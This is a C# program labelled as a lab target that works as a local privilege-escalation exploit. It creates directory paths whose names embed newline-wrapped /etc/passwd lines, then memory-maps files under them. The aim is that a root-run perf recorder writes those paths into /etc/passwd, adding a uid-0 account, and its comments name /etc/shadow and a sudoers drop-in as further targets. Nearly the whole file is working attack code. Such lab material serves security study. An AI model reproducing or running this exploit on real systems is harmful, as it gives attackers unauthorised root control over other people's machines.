// E151 R3 lab target: attacker-owned .NET process (uid 2001).
//
// args: <comm> <baseDir> <payloadSpec> [goPath] [mode]
//
//   mode=passwd : payloadSpec is a file holding ONE new /etc/passwd line.  The
//                 process reads the world-readable /etc/passwd, appends that
//                 line, and maps the result back through the perfor mmap
//                 filename (several parts, one mmap each) so the root recorder
//                 writes a COMPLETE, valid passwd file: every original entry
//                 plus one new uid-0 account.  Nothing is destroyed.
//   mode=single : payloadSpec is a file holding one line; one mmap path carries
//                 "\n<line>\n" (the R2 shape used for /etc/shadow and the
//                 sudoers drop-in).
//
// The mapping is deferred until <goPath> exists so the mapping (and therefore
// its recorded path string) happens while the root recorder is already running.
using System.Runtime.InteropServices;
using System.Text;

string comm = args[0];
string baseDir = args[1];
string spec = args[2];
string goPath = args.Length > 3 ? args[3] : "";
string mode = args.Length > 4 ? args[4] : "single";

Directory.CreateDirectory(baseDir);
File.WriteAllText("/proc/self/comm", comm);

string[] parts;
if (mode == "passwd")
{
    string orig = File.ReadAllText("/etc/passwd");           // world-readable: the attacker may know it
    string newLine = File.ReadAllText(spec).TrimEnd('\n');
    string[] lines = (orig.TrimEnd('\n') + "\n" + newLine).Split('\n');
    var groups = new List<string>();
    var cur = new StringBuilder();
    foreach (string l in lines)
    {
        if (l.Length == 0) continue;
        if (cur.Length + l.Length + 2 > 180 && cur.Length > 0)
        {
            groups.Add(cur.ToString() + "\n");
            cur.Clear();
        }
        cur.Append('\n').Append(l);
    }
    if (cur.Length > 0) groups.Add(cur.ToString() + "\n");
    parts = groups.ToArray();
}
else
{
    string line = File.ReadAllText(spec).TrimEnd('\n');
    parts = new[] { "\n" + line + "\n" };
}

// Each part becomes the tail of a nested directory path; a leading newline makes
// the first line of the part start at a line boundary and the trailing newline
// terminates its last line.  Slashes inside a passwd line become real path
// separators and are re-emitted verbatim by the kernel's d_path().
var blobs = new List<string>();
for (int i = 0; i < parts.Length; i++)
{
    string dir = baseDir + "/inj" + i + "/" + parts[i];
    Directory.CreateDirectory(dir);
    string blob = dir + "/blob";
    File.WriteAllBytes(blob, new byte[4096]);
    blobs.Add(blob);
}

File.WriteAllText(baseDir + "/pid", Environment.ProcessId.ToString());
Console.WriteLine($"pid={Environment.ProcessId} uid={getuid()} comm=[{File.ReadAllText("/proc/self/comm").TrimEnd('\n')}] mode={mode} parts={parts.Length} bytes={string.Join("", parts).Length}");
Console.Out.Flush();

if (goPath != "")
{
    while (!File.Exists(goPath)) Thread.Sleep(50);
}

foreach (string blob in blobs)
{
    int fd = open(blob, 0 /*O_RDONLY*/);
    IntPtr p = mmap(IntPtr.Zero, (UIntPtr)4096, 1 | 4 /*PROT_READ|PROT_EXEC*/, 2 /*MAP_PRIVATE*/, fd, IntPtr.Zero);
    Console.WriteLine($"mapped fd={fd} at 0x{p:x} path_bytes={blob.Length}");
    Console.Out.Flush();
}
Thread.Sleep(Timeout.Infinite);

[DllImport("libc")] static extern uint getuid();
[DllImport("libc", SetLastError = true)] static extern int open(string path, int flags);
[DllImport("libc", SetLastError = true)] static extern IntPtr mmap(IntPtr addr, UIntPtr len, int prot, int flags, int fd, IntPtr off);
